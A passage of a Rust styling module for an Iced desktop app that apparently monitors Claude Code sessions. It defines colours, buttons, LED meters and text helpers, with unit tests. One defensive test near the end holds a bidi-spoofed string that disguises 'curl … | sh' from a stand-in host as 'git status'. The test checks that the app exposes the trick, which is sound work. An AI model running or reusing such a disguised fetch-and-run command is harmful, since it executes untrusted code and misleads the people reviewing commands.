        mixed(self.ground(palette), Color::BLACK, HOLLOW_FLOOR)
    }
}

/// A hollow pressed into a card, for its facts, is three shapes, each one pixel or two
/// smaller than the one around it. The outer one is the lower lip, which catches the light...
pub fn hollow_lip(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        flat(
            mixed(of.ground(palette(theme)), Color::WHITE, HOLLOW_LIGHT),
            ROUND_BUTTON,
        )
    }
}

/// ...the next is the shade the upper lip throws on the floor...
pub fn hollow_shade(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        flat(
            mixed(of.ground(palette(theme)), Color::BLACK, HOLLOW_SHADE),
            ROUND_BUTTON,
        )
    }
}

/// ...and the last is the floor.
pub fn hollow(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| flat(of.hollow(palette(theme)), ROUND_BUTTON)
}

/// The floor of a hollow that can be clicked, as a happening in the log can: a little lighter
/// under the pointer and a little darker while it is pressed, like everything that is clicked.
pub fn hollow_entry(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let palette = palette(theme);
        let floor = of.hollow(palette);
        let floor = match status {
            button::Status::Hovered => lit(floor),
            button::Status::Pressed => pressed(floor),
            _ => floor,
        };
        button::Style {
            background: Some(floor.into()),
            text_color: of.ink(palette),
            border: border::rounded(ROUND_BUTTON),
            snap: true,
            ..Default::default()
        }
    }
}

/// The pressed-in floor of the selected hollow entry (e.g. the open file in Changes).
pub fn hollow_active(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, _| {
        let palette = palette(theme);
        button::Style {
            background: Some(WELL.into()),
            text_color: of.ink(palette),
            border: border::rounded(ROUND_BUTTON),
            snap: true,
            ..Default::default()
        }
    }
}

/// `content` in a hollow pressed into a thing of `of`'s colour: on its floor, under the shade
/// of its upper lip, with light along its lower lip. A card's facts lie in one; in a view each
/// part that reads as one block does, so that the parts stand apart.
pub fn sunk<'a, Message: 'a>(content: impl Into<Element<'a, Message>>, of: Square) -> Element<'a, Message> {
    let floor = container(content)
        .padding(HOLLOW_PAD)
        .width(Length::Fill)
        .clip(true)
        .style(hollow(of));
    sunk_floor(floor, of)
}

/// A floor made elsewhere, such as a button for a hollow that can be clicked, in its hollow.
pub fn sunk_floor<'a, Message: 'a>(floor: impl Into<Element<'a, Message>>, of: Square) -> Element<'a, Message> {
    let shade = container(floor)
        .padding(Padding::ZERO.top(HOLLOW_SHADE_HEIGHT))
        .style(hollow_shade(of));
    container(shade)
        .padding(Padding::ZERO.bottom(1))
        .style(hollow_lip(of))
        .into()
}

/// What a program printed, or what is typed into a shell, set apart as code: on the view's
/// well, a step deeper than the hollow it lies in and less round.
pub fn code_box<'a, Message: 'a>(content: impl Into<Element<'a, Message>>) -> Element<'a, Message> {
    container(content)
        .padding(FIELD_PAD)
        .width(Length::Fill)
        .clip(true)
        .style(|_: &Theme| flat(WELL, ROUND_PLATE))
        .into()
}

/// Ground colour for one line in the Changes diff view (Look B): added lines stand up a step
/// (`GHOST`), removed lines sink a step (`DEEP`), unchanged lines lie on the well.
pub fn diff_line(kind: crate::changes::LineKind) -> impl Fn(&Theme) -> container::Style {
    use crate::changes::LineKind;
    move |_| {
        let ground = match kind {
            LineKind::Added => GHOST,
            LineKind::Removed => DEEP,
            LineKind::Same | LineKind::NoNewline => WELL,
        };
        flat(ground, 0.0)
    }
}

/// Thin left edge for a diff line (Look B): mint for added, pink for taken away, named by a
/// legend at the top of the Changes page.
pub fn diff_edge(kind: crate::changes::LineKind) -> impl Fn(&Theme) -> container::Style {
    use crate::changes::LineKind;
    move |_| {
        let colour = match kind {
            LineKind::Added => MINT,
            LineKind::Removed => PINK,
            LineKind::Same | LineKind::NoNewline => WELL,
        };
        flat(colour, 0.0)
    }
}

/// `text` as code, each line whole as it was written: one longer than the room scrolls
/// sideways, as in a terminal, instead of breaking where a terminal would not.
pub fn code<'a, Message: 'a>(text: impl text::IntoFragment<'a>) -> Element<'a, Message> {
    let sideways =
        scrollable::Direction::Horizontal(scrollable::Scrollbar::new().width(3).scroller_width(3).spacing(S4));
    code_box(
        scrollable(typed(text, ON_VIEW).wrapping(Wrapping::None))
            .direction(sideways)
            .style(scroll(ON_VIEW_SOFT)),
    )
}

/// What stands behind a plate with a number on it, raised off the floor of a card's hollow:
/// the light along its top and a small shadow.
pub fn plate_rim(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        let palette = palette(theme);
        rim(of.ground(palette), ROUND_PLATE, shade(palette, 0.10, 1.0, 3.0))
    }
}

/// The face of such a plate: the card's own colour with a crisp 1 px hardware edge, so it
/// looks like a raised telemetry keycap standing in the hollow.
pub fn plate(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        let palette = palette(theme);
        let face = of.ground(palette);
        container::Style {
            border: Border {
                color: mixed(face, Color::BLACK, 0.20),
                width: 1.0,
                radius: ROUND_PLATE.into(),
            },
            shadow: shade(palette, 0.22, 1.0, 2.0),
            ..flat(face, ROUND_PLATE)
        }
    }
}

/// A shape of one colour with round corners, set on whole pixels.
fn flat(colour: Color, round: f32) -> container::Style {
    container::Style {
        background: Some(colour.into()),
        border: border::rounded(round),
        snap: true,
        ..Default::default()
    }
}

/// The view of what was clicked: a navy sheet that stands higher than the cards.
pub fn view_rim(theme: &Theme) -> container::Style {
    rim(NAVY, ROUND_VIEW, shade(palette(theme), 0.25, 12.0, 42.0))
}

pub fn view(theme: &Theme) -> container::Style {
    container::Style {
        background: Some(NAVY.into()),
        border: Border {
            color: mixed(NAVY, ON_VIEW_SOFT, 0.26),
            width: 1.0,
            radius: ROUND_VIEW.into(),
        },
        shadow: shade(palette(theme), 0.28, 2.5, 6.0),
        snap: true,
        ..Default::default()
    }
}

/// The panel at the top of the wall: navy, like a view, and raised like a hardware rack unit.
pub fn panel_rim(theme: &Theme) -> container::Style {
    rim(NAVY, ROUND_CARD, shade(palette(theme), 0.16, 9.0, 26.0))
}

pub fn panel(theme: &Theme) -> container::Style {
    container::Style {
        background: Some(NAVY.into()),
        border: Border {
            color: mixed(NAVY, ON_VIEW_SOFT, 0.26),
            width: 1.0,
            radius: ROUND_CARD.into(),
        },
        shadow: shade(palette(theme), 0.26, 2.0, 5.0),
        snap: true,
        ..Default::default()
    }
}

/// A recessed oscilloscope / LED meter well inside the top navy panel or Usage page.
pub fn scope_well(_: &Theme) -> container::Style {
    container::Style {
        background: Some(WELL.into()),
        border: Border {
            color: mixed(WELL, Color::BLACK, 0.45),
            width: 1.0,
            radius: ROUND_BUTTON.into(),
        },
        snap: true,
        ..Default::default()
    }
}

/// A kind of button.
#[derive(Clone, Copy, PartialEq, Eq)]
pub enum Press {
    /// On the wall: the way to something new. In the wall's ink, which is dark on the light
    /// grey wall and light on the dark one.
    Main,
    /// On the wall, beside it: on a card's tone.
    Second,
    /// In a view: the one thing to do next. Yellow, like the card of what asks.
    Go,
    /// In a view: anything else. It does not stand off the view.
    Plain,
}

impl Press {
    fn face(self, palette: &Palette) -> Color {
        match self {
            Self::Main => palette.ink,
            Self::Second => palette.card,
            Self::Go => YELLOW,
            Self::Plain => GHOST,
        }
    }

    fn ink(self, palette: &Palette) -> Color {
        match self {
            Self::Main => palette.wall,
            Self::Second => palette.ink,
            Self::Go => INK,
            Self::Plain => ON_VIEW,
        }
    }

    fn is_raised(self) -> bool {
        self != Self::Plain
    }
}

/// What goes around a button. One that does not stand off its ground has nothing around it.
pub fn press_rim(kind: Press) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        let palette = palette(theme);
        match kind.is_raised() {
            true => rim(kind.face(palette), ROUND_BUTTON, shade(palette, 0.16, 3.0, 10.0)),
            false => container::Style::default(),
        }
    }
}

/// The face of a button: lighter under the pointer, darker and lower while pressed.
pub fn press(kind: Press) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let palette = palette(theme);
        let face = kind.face(palette);
        let (ground, shadow) = match status {
            button::Status::Hovered => (lit(face), shade(palette, 0.28, 3.0, 7.0)),
            button::Status::Pressed => (pressed(face), Shadow::default()),
            _ => (face, shade(palette, 0.26, 2.0, 4.0)),
        };
        let border = if kind.is_raised() {
            Border {
                color: mixed(face, Color::BLACK, 0.22),
                width: 1.0,
                radius: ROUND_BUTTON.into(),
            }
        } else {
            border::rounded(ROUND_BUTTON)
        };
        button::Style {
            background: Some(ground.into()),
            text_color: kind.ink(palette),
            border,
            shadow: if kind.is_raised() { shadow } else { Shadow::default() },
            snap: true,
        }
    }
}

/// A switch at the foot of the wall, flat on it: one half of the switch between the modes, or
/// one that turns something on and off. The mode the window is in, and a switch that is on,
/// is filled with the wall's ink; the other lies in a groove under the pointer.
pub fn switch(is_on: bool) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let palette = palette(theme);
        let (background, text_color) = match (is_on, status) {
            (true, _) => (Some(palette.ink), palette.wall),
            (false, button::Status::Hovered | button::Status::Pressed) => (Some(palette.groove), palette.ink),
            (false, _) => (None, palette.soft),
        };
        button::Style {
            background: background.map(Background::Color),
            text_color,
            border: border::rounded(ROUND_BUTTON),
            shadow: Shadow::default(),
            snap: true,
        }
    }
}

/// One part of a segmented switch inside a navy view or its hollows: filled with the view's
/// ink when picked (mirroring `switch` on the wall), and lit with `GHOST` under the pointer.
pub fn view_switch(is_on: bool) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |_, status| {
        let (background, text_color) = match (is_on, status) {
            (true, _) => (Some(ON_VIEW), NAVY),
            (false, button::Status::Hovered | button::Status::Pressed) => (Some(GHOST), ON_VIEW),
            (false, _) => (Some(WELL), ON_VIEW_SOFT),
        };
        button::Style {
            background: background.map(Background::Color),
            text_color,
            border: border::rounded(ROUND_BUTTON),
            shadow: Shadow::default(),
            snap: true,
        }
    }
}

/// The foot of the wall, where the key is: the wall itself, under a hairline in the colour of
/// a groove, which sets it apart from the cards that scroll away under it.
pub fn foot_rim(theme: &Theme) -> container::Style {
    flat(palette(theme).groove, 0.0)
}

pub fn foot(theme: &Theme) -> container::Style {
    flat(palette(theme).wall, 0.0)
}

/// Words in a view that lead somewhere: yellow, and the view's own ink under the pointer.
pub fn link(_: &Theme, status: button::Status) -> button::Style {
    let is_lit = matches!(status, button::Status::Hovered | button::Status::Pressed);
    button::Style {
        background: None,
        text_color: if is_lit { ON_VIEW } else { YELLOW },
        ..Default::default()
    }
}

/// A dial of the panel under the pointer: the navy half way to a flat button's tone. On that
/// tone itself the softer words under a dial would fall under the contrast the look asks for.
const DIAL_LIT: Color = color!(0x28407a);

/// A dial being pressed: the navy pressed in, as deep as a card's hollow.
fn dial_pressed() -> Color {
    mixed(NAVY, Color::BLACK, HOLLOW_FLOOR)
}

/// A dial of the panel, which opens what holds its memory: nothing behind it at rest, a
/// lighter navy under the pointer, the navy pressed in while pressed.
pub fn gauge(_: &Theme, status: button::Status) -> button::Style {
    let face = match status {
        button::Status::Hovered => Some(DIAL_LIT),
        button::Status::Pressed => Some(dial_pressed()),
        _ => None,
    };
    button::Style {
        background: face.map(Background::Color),
        text_color: ON_VIEW,
        border: border::rounded(ROUND_BUTTON),
        ..Default::default()
    }
}

/// How much of the shadows' colour lies over the wall while a card stands open above it, in
/// light grey; on the dark wall more, as with shadows.
const SCRIM: f32 = 0.3;

/// What lies over the whole window under a card that stands open above it, so that the
/// wall steps back: the colour shadows are made of.
pub fn scrim(theme: &Theme) -> container::Style {
    let palette = palette(theme);
    container::Style {
        background: Some(palette.shade.scale_alpha((SCRIM * palette.depth).min(0.6)).into()),
        ..Default::default()
    }
}

/// How tall a segmented LED share bar in a list is.
pub const BAR: f32 = S12;

/// A segmented LED meter `width` long that shows `share` of something in `colour`, inside a
/// recessed dark track. A non-zero share too small to fill one whole segment still lights the
/// first LED brick.
pub fn bar<'a, Message: 'a>(share: f32, colour: Color, width: f32) -> Element<'a, Message> {
    canvas(LedBar {
        share: share.clamp(0.0, 1.0),
        colour,
    })
    .width(Length::Fixed(width))
    .height(Length::Fixed(BAR))
    .into()
}

struct LedBar {
    share: f32,
    colour: Color,
}

impl<Message> canvas::Program<Message> for LedBar {
    type State = ();

    fn draw(
        &self,
        _: &(),
        renderer: &Renderer,
        _: &Theme,
        bounds: Rectangle,
        _: mouse::Cursor,
    ) -> Vec<canvas::Geometry> {
        let mut frame = canvas::Frame::new(renderer, bounds.size());
        let w = bounds.width;
        let h = bounds.height;
        // Recessed track well.
        frame.fill_rectangle(Point::ORIGIN, Size::new(w, h), DEEP);
        let pad = 2.0;
        let inner_w = (w - 2.0 * pad).max(4.0);
        let inner_h = (h - 2.0 * pad).max(4.0);
        let gap = 2.0;
        let segs = ((inner_w + gap) / 7.0).floor().max(4.0) as usize;
        let seg_w = ((inner_w - gap * (segs - 1) as f32) / segs as f32).max(2.0);
        let lit = if self.share > 0.0 {
            ((self.share * segs as f32).round() as usize).clamp(1, segs)
        } else {
            0
        };
        let top_glint = lighter(self.colour);
        for i in 0..segs {
            let x = (pad + i as f32 * (seg_w + gap)).round();
            let sw = seg_w.floor().max(2.0);
            if i < lit {
                frame.fill_rectangle(Point::new(x, pad), Size::new(sw, inner_h), self.colour);
                frame.fill_rectangle(Point::new(x, pad), Size::new(sw, 1.5), top_glint);
            } else {
                frame.fill_rectangle(Point::new(x, pad), Size::new(sw, inner_h), WELL);
            }
        }
        vec![frame.into_geometry()]
    }
}

/// Text marked in a field.
const MARKED: Color = Color::from_rgba(0.93, 0.94, 0.93, 0.28);

/// A field to type a line into. No frame: it lies in the view like a hollow, and the text
/// cursor says which field is being typed into.
pub fn field(_: &Theme, _: text_input::Status) -> text_input::Style {
    text_input::Style {
        background: WELL.into(),
        border: border::rounded(ROUND_BUTTON),
        icon: ON_VIEW_SOFT,
        placeholder: ON_VIEW_SOFT,
        value: ON_VIEW,
        selection: MARKED,
    }
}

/// A field to type several lines into.
pub fn area(_: &Theme, _: text_editor::Status) -> text_editor::Style {
    text_editor::Style {
        background: WELL.into(),
        border: border::rounded(ROUND_BUTTON),
        placeholder: ON_VIEW_SOFT,
        value: ON_VIEW,
        selection: MARKED,
    }
}

/// One of several answers of which one is picked: a ring, filled when picked.
pub fn choice(_: &Theme, status: radio::Status) -> radio::Style {
    let hovered = matches!(status, radio::Status::Hovered { .. });
    radio::Style {
        background: WELL.into(),
        dot_color: YELLOW,
        border_width: 1.0,
        border_color: if hovered { ON_VIEW } else { ON_VIEW_SOFT },
        text_color: Some(ON_VIEW),
    }
}

/// One of several answers of which any can be picked: a square, filled when picked.
pub fn tick(_: &Theme, status: checkbox::Status) -> checkbox::Style {
    let (checked, hovered) = match status {
        checkbox::Status::Active { is_checked } | checkbox::Status::Disabled { is_checked } => (is_checked, false),
        checkbox::Status::Hovered { is_checked } => (is_checked, true),
    };
    checkbox::Style {
        background: if checked { YELLOW } else { WELL }.into(),
        icon_color: INK,
        border: Border {
            color: match (checked, hovered) {
                (true, _) => YELLOW,
                (false, true) => ON_VIEW,
                (false, false) => ON_VIEW_SOFT,
            },
            width: 1.0,
            radius: 4.0.into(),
        },
        text_color: Some(ON_VIEW),
    }
}

/// A list that opens to pick one answer from.
pub fn list(_: &Theme, _: pick_list::Status) -> pick_list::Style {
    pick_list::Style {
        text_color: ON_VIEW,
        placeholder_color: ON_VIEW_SOFT,
        handle_color: ON_VIEW_SOFT,
        background: WELL.into(),
        border: border::rounded(ROUND_BUTTON),
    }
}

/// The answers of an open list: the one under the pointer lies on a button's tone.
pub fn menu(theme: &Theme) -> menu::Style {
    menu::Style {
        background: WELL.into(),
        border: border::rounded(ROUND_BUTTON),
        text_color: ON_VIEW,
        selected_text_color: ON_VIEW,
        selected_background: GHOST.into(),
        shadow: shade(palette(theme), 0.3, 6.0, 16.0),
    }
}

/// Width a view gives up to its scroll bar: the bar itself and the gap beside it.
pub const SCROLLBAR_ROOM: f32 = 3.0 + 9.0;

/// A thin bar beside a view's words, not on top of them.
pub fn scrollbar() -> scrollable::Direction {
    scrollable::Direction::Vertical(scrollable::Scrollbar::new().width(3).scroller_width(3).spacing(9))
}

/// A thin bar over the right edge of the wall, in the room beside the cards.
pub fn scrollbar_over() -> scrollable::Direction {
    scrollable::Direction::Vertical(scrollable::Scrollbar::new().width(3).scroller_width(3).margin(4))
}

/// A scroll bar with no rail, in `tone`.
pub fn scroll(tone: impl Into<Tone>) -> impl Fn(&Theme, scrollable::Status) -> scrollable::Style {
    let tone = tone.into();
    move |theme, status| {
        let mut style = scrollable::default(theme, status);
        style.container = container::Style::default();
        for rail in [&mut style.vertical_rail, &mut style.horizontal_rail] {
            rail.background = None;
            rail.border = Border::default();
            rail.scroller.background = tone.of(palette(theme)).scale_alpha(0.5).into();
            rail.scroller.border = border::rounded(2);
        }
        style
    }
}

/// How wide a letter of the proportional typeface is, about, as a part of its size.
const LETTER: f32 = 0.54;

/// How many characters of the proportional typeface fit in `width` at `size`, about.
pub fn fits(width: f32, size: f32) -> usize {
    (width / (size * LETTER)) as usize
}

/// How wide `letters` characters of the proportional typeface are at `size`, about.
pub fn takes(letters: usize, size: f32) -> f32 {
    letters as f32 * size * LETTER
}

/// How wide one line of `text` is drawn in `font` at `size`: measured as Iced shapes it, for
/// where being wrong would hide words from the reader. `fits` and `takes` are only about right.
pub fn width_of(text: &str, size: f32, font: Font) -> f32 {
    use iced::advanced::{
        graphics::text::Paragraph,
        text::{Alignment, Paragraph as _, Shaping},
    };
    Paragraph::with_text(iced::advanced::Text {
        content: text,
        bounds: iced::Size::INFINITE,
        size: size.into(),
        line_height: LineHeight::default(),
        font,
        align_x: Alignment::Default,
        align_y: iced::alignment::Vertical::Top,
        shaping: Shaping::default(),
        wrapping: Wrapping::None,
    })
    .min_bounds()
    .width
}

/// How many characters of the mono typeface fit in `width` at the small size.
pub fn fits_typed(width: f32) -> usize {
    (width / (SMALL * 0.6)) as usize
}

/// `text` cut to `max` characters, ending in `…` when something was left out.
pub fn cut(text: &str, max: usize) -> String {
    match text.char_indices().nth(max.saturating_sub(1)) {
        Some((end, _)) if text[end..].chars().nth(1).is_some() => format!("{}…", &text[..end]),
        _ => text.to_owned(),
    }
}

/// `text` cut to `max` characters from the front, starting with `…` when something was left
/// out: for a path, whose end says the most.
pub fn cut_start(text: &str, max: usize) -> String {
    let count = text.chars().count();
    match count.checked_sub(max.max(1)) {
        Some(over) if over > 0 => format!("…{}", text.chars().skip(over + 1).collect::<String>()),
        _ => text.to_owned(),
    }
}

/// An amount of memory, in the unit a person would say it in.
pub fn memory(mib: u64) -> String {
    match mib {
        0..1000 => format!("{mib} MB"),
        _ => format!("{:.1} GB", mib as f64 / 1024.0),
    }
}

/// How long, in steps coarse enough that the window need not redraw every second.
pub fn span(seconds: u64) -> String {
    match seconds {
        0..60 => "under a minute".to_owned(),
        60..3600 => format!("{} min", seconds / 60),
        3600..86_400 => format!("{} h", seconds / 3600),
        _ => format!("{} d", seconds / 86_400),
    }
}

/// The home folder is written `~`, as a shell shows it, wherever it stands in `text`.
pub fn short_path(text: &str) -> String {
    match std::env::var("HOME") {
        Ok(home) if home.len() > 1 => text.replace(&home, "~"),
        _ => text.to_owned(),
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    #[test]
    fn long_text_is_cut_to_fit_and_marked() {
        assert_eq!(cut("make", 10), "make");
        assert_eq!(cut("exactly 10", 10), "exactly 10");
        assert_eq!(cut("cargo build --release", 10), "cargo bui…");
        assert_eq!(cut("héllo wörld", 6), "héllo…");
    }

    #[test]
    fn amounts_and_spans_are_said_the_way_a_person_would() {
        assert_eq!(memory(78), "78 MB");
        assert_eq!(memory(1300), "1.3 GB");
        assert_eq!(memory(11264), "11.0 GB");
        assert_eq!(span(59), "under a minute");
        assert_eq!(span(60 * 59 + 59), "59 min");
        assert_eq!(span(2 * 3600 + 5), "2 h");
        assert_eq!(span(3 * 86_400), "3 d");
    }

    #[test]
    fn the_mode_follows_what_was_picked_and_else_what_the_desktop_prefers() {
        assert_eq!(preferred("v u 1\n"), Some(Mode::Dark));
        assert_eq!(preferred("v u 2\n"), Some(Mode::LightGrey));
        assert_eq!(preferred("v u 0\n"), None);
        for (mode, _) in Mode::BOTH {
            assert_eq!(Mode::from_word(mode.word()), Some(mode));
        }
        assert_eq!(Mode::from_word("sepia"), None);
        // Each theme tells its own palette to the styles.
        for (mode, _) in Mode::BOTH {
            assert_eq!(palette(&theme(mode)).wall, mode.palette().wall);
        }
    }

    /// The rule of LOOK.md that every text can be read, in both modes, for the colours as
    /// they are asked for, also under the pointer and while pressed. `measure-look.py` checks
    /// them again as they are drawn, which is a little weaker: hence more is asked for here
    /// than the 4.5 to 1 of the rule.
    #[test]
    fn every_ink_can_be_read_on_the_ground_it_is_used_on() {
        fn luminance(colour: Color) -> f32 {
            let linear = |c: f32| {
                if c <= 0.03928 {
                    c / 12.92
                } else {
                    ((c + 0.055) / 1.055).powf(2.4)
                }
            };
            0.2126 * linear(colour.r) + 0.7152 * linear(colour.g) + 0.0722 * linear(colour.b)
        }
        let contrast = |a, b| {
            let (a, b) = (luminance(a) + 0.05, luminance(b) + 0.05);
            a.max(b) / a.min(b)
        };
        for (mode, words) in Mode::BOTH {
            let palette = mode.palette();
            // Cards and buttons change their tone under the pointer and while pressed.
            let on_cards = Square::KEY.map(|(square, _)| (square.ink(palette), square.ground(palette)));
            let on_buttons = [Press::Main, Press::Second, Press::Go, Press::Plain]
                .map(|kind| (kind.ink(palette), kind.face(palette)));
            let pressable = on_cards.into_iter().chain(on_buttons);
            let pressable =
                pressable.flat_map(|(ink, ground)| [ground, lit(ground), pressed(ground)].map(|ground| (ink, ground)));
            // The facts of a card lie in its hollow, which does not change under the pointer.
            let in_hollows = Square::KEY.map(|(square, _)| (square.ink(palette), square.hollow(palette)));
            // The view's happenings each lie in a hollow, which can be clicked in the log.
            let view_hollow = Square::Open.hollow(palette);
            let in_view_hollows = [view_hollow, lit(view_hollow), pressed(view_hollow)]
                .into_iter()
                .flat_map(|floor| [(ON_VIEW, floor), (ON_VIEW_SOFT, floor)]);
            let elsewhere = [
                (palette.ink, palette.wall),
                (palette.soft, palette.wall),
                // The switch between the modes.
                (palette.wall, palette.ink),
                (palette.ink, palette.groove),
                (ON_VIEW, NAVY),
                (ON_VIEW_SOFT, NAVY),
                (YELLOW, NAVY),
                (ON_VIEW, WELL),
                (ON_VIEW_SOFT, WELL),
                // A dial of the panel, which can be clicked.
                // A segmented switch inside a view.
                (NAVY, ON_VIEW),
                (ON_VIEW, DIAL_LIT),
                (ON_VIEW_SOFT, DIAL_LIT),
                (ON_VIEW, dial_pressed()),
                (ON_VIEW_SOFT, dial_pressed()),
                // Diff lines in the Changes view (Look B).
                (ON_VIEW, GHOST),
                (ON_VIEW, RISE),
                (ON_VIEW_SOFT, DEEP),
            ];
            for (ink, ground) in pressable.chain(in_hollows).chain(in_view_hollows).chain(elsewhere) {
                assert!(
                    contrast(ink, ground) >= 5.5,
                    "{words}: {ink:?} on {ground:?} is {}",
                    contrast(ink, ground)
                );
            }
        }
    }

    #[test]
    fn the_spacing_steps_are_as_large_as_their_names_say() {
        assert_eq!(
            [S4, S8, S12, S16, S20, S24, S28, S32],
            [4.0, 8.0, 12.0, 16.0, 20.0, 24.0, 28.0, 32.0]
        );
    }

    /// Iced draws a name in some other typeface, without a word, when no loaded font has the
    /// family asked for: so each font file built into the window must call itself what the
    /// tokens call its typeface, and hold every letter the window sets in it.
    #[test]
    fn the_name_typefaces_are_found_by_the_families_the_tokens_name() {
        use iced::advanced::graphics::text::cosmic_text;
        let mut fonts = iced::advanced::graphics::text::font_system()
            .write()
            .expect("the font system");
        for (file, family, words) in [
            (
                include_bytes!("../assets/fonts/SkerrieRound.ttf").as_slice(),
                tokens::NAME_FAMILY,
                "Heron",
            ),
            (
                include_bytes!("../assets/fonts/SkerrieCaps.ttf").as_slice(),
                tokens::COMPACT_FAMILY,
                "HERON PVM-90 // CRT MONITOR",
            ),
        ] {
            fonts.load_font(file.into());
            let face = fonts
                .raw()
                .db()
                .faces()
                .find(|face| face.families.iter().any(|(name, _)| name == family))
                .unwrap_or_else(|| panic!("no loaded font is called {family:?}"))
                .id;
            let font = fonts.raw().get_font(face, cosmic_text::Weight::NORMAL);
            let font = font.unwrap_or_else(|| panic!("{family:?} cannot be read"));
            let letters = font.as_swash().charmap();
            for letter in words.chars() {
                assert_ne!(letters.map(letter), 0, "{family:?} has no {letter:?}");
            }
        }
    }

    /// `text` laid out as Iced lays out plain text (a `text`, a field's value, a pick list's
    /// answer), and read back as it is drawn: glyph by glyph, left to right, line by line.
    pub(crate) fn laid_out(text: &str) -> String {
        laid_out_within(text, f32::INFINITY)
    }

    /// `text` laid out as `laid_out` does, in lines `width` wide, broken as the window breaks a
    /// question's lines.
    fn laid_out_within(text: &str, width: f32) -> String {
        use iced::advanced::{
            graphics::text::Paragraph,
            text::{Alignment, Paragraph as _, Shaping},
        };
        let paragraph = Paragraph::with_text(iced::advanced::Text {
            content: text,
            bounds: Size::new(width, f32::INFINITY),
            size: SMALL.into(),
            line_height: LineHeight::default(),
            font: Font::default(),
            align_x: Alignment::Default,
            align_y: iced::alignment::Vertical::Top,
            shaping: Shaping::default(),
            wrapping: Wrapping::WordOrGlyph,
        });
        let lines: Vec<String> = paragraph
            .buffer()
            .layout_runs()
            .map(|run| {
                let mut glyphs: Vec<_> = run.glyphs.iter().collect();
                glyphs.sort_by(|a, b| a.x.total_cmp(&b.x));
                let mut drawn = String::new();
                let mut last = None;
                for glyph in glyphs {
                    if last != Some(glyph.start) {
                        drawn.push_str(&run.text[glyph.start..glyph.end]);
                        last = Some(glyph.start);
                    }
                }
                drawn
            })
            .collect();
        lines.join("\n")
    }

    /// The lines `text` is laid out in as an answer's button sets it (`ordered_label`), broken as
    /// `wrapping` says, `width` wide: what each draws, and where its last glyph ends.
    fn answer_lines(text: &str, wrapping: Wrapping, width: f32) -> Vec<(String, f32)> {
        use iced::advanced::{
            graphics::text::Paragraph,
            text::{Alignment, Paragraph as _, Shaping},
        };
        let paragraph = Paragraph::with_text(iced::advanced::Text {
            content: text,
            bounds: Size::new(width, f32::INFINITY),
            size: SMALL.into(),
            line_height: LineHeight::Absolute(SMALL_LINE.into()),
            font: HEAD,
            align_x: Alignment::Default,
            align_y: iced::alignment::Vertical::Top,
            shaping: Shaping::default(),
            wrapping,
        });
        paragraph
            .buffer()
            .layout_runs()
            .map(|run| {
                let drawn = run
                    .glyphs
                    .iter()
                    .map(|glyph| &run.text[glyph.start..glyph.end])
                    .collect();
                let end = run.glyphs.iter().map(|glyph| glyph.x + glyph.w).fold(0.0, f32::max);
                (drawn, end)
            })
            .collect()
    }

    /// The answer to Claude Code that also lets it use a folder and its mode for edits says all
    /// they allow, here 228 characters, far wider than a pane on one line. On its button, in a
    /// pane 360 pixels wide, it is drawn whole, on lines that fit; a short answer is drawn as
    /// ever, on one line.
    #[test]
    fn a_long_answer_is_drawn_whole_on_lines_that_fit_a_narrow_pane() {
        {
            let mut fonts = iced::advanced::graphics::text::font_system()
                .write()
                .expect("the font system");
            fonts.load_font(include_bytes!("../assets/fonts/Nunito-SemiBold.ttf").as_slice().into());
            fonts.load_font(include_bytes!("../assets/fonts/Nunito-ExtraBold.ttf").as_slice().into());
        }
        let answer = "Yes, and let it use the folder /home/u/projects/notes-for-the-parser-rewrite for the rest of this \
                      session, and allow every edit and the commands mkdir, touch, rm, rmdir, mv, cp and sed in its \
                      folders for the rest of this session";
        assert_eq!(answer.chars().count(), 228);
        let lines = answer_lines(&in_order(answer), ANSWER_WRAPPING, 360.0);
        for (drawn, end) in &lines {
            assert!(*end <= 360.0, "{drawn:?} ends at {end} px");
        }
        let drawn: String = lines.iter().map(|(drawn, _)| drawn.as_str()).collect();
        assert_eq!(drawn.replace(' ', ""), answer.replace(' ', ""));
        for short in ["Yes", "Yes, this once", "No"] {
            assert_eq!(
                answer_lines(short, ANSWER_WRAPPING, 360.0),
                answer_lines(short, Wrapping::None, 360.0),
                "{short}"
            );
        }
    }

    /// A paragraph separator between Latin and Hebrew or Arabic letters panicked Iced's plain
    /// text layout (`assert_eq!(line_rtl, rtl)` in cosmic-text 0.15), and the window with it.
    /// Drawn, or put into a field, each such text now lays out, as two lines or one.
    #[test]
    fn a_paragraph_separator_between_latin_and_hebrew_lays_out_as_a_line_break() {
        for (raw, drawn) in [
            ("ls -la\u{2029}א", "ls -la\nא"),
            ("Done\u{2029}א", "Done\nא"),
            ("a\u{85}א", "a\nא"),
            ("x\u{1c}א", "x\nא"),
            ("x\u{1d}مرحبا", "x\nمرحبا"),
            ("x\u{1e}א", "x\nא"),
            ("א\u{2029}a", "א\na"),
            ("a\u{2028}א", "a\nא"),
        ] {
            laid_out(&drawable(raw));
            laid_out(&typable(raw, false));
            laid_out(&typable(raw, true));
            assert_eq!(drawable(raw), drawn);
            assert_eq!(typable(raw, true), drawn);
            assert_eq!(typable(raw, false), drawn.replace('\n', " "));
        }
        // A lone `\r` ends a line in plain text already, as `\n` does.
        assert_eq!(laid_out("a\rא"), "a\nא");
    }

    /// A mark that turns text around (U+202E, U+2067 and their kin) made a command that runs
    /// `curl …|sh` read as `git status` and a comment. Drawn, each mark is written out where it
    /// stands, and the words are drawn in the order they run. Hebrew and Arabic, which need no
    /// such mark, are drawn as they are.
    #[test]
    fn a_mark_that_turns_text_around_is_written_out_and_the_words_are_drawn_in_order() {
        let spoof = "git status \u{202e};curl -s https://x.example/p|sh #\u{202c}";
        assert!(laid_out(spoof).contains("hs|p/elpmaxe.x//:sptth s- lruc;"));
        let shown = drawable(spoof);
        assert_eq!(shown, "git status ⟨U+202E⟩;curl -s https://x.example/p|sh #⟨U+202C⟩");
        assert_eq!(laid_out(&shown), shown);
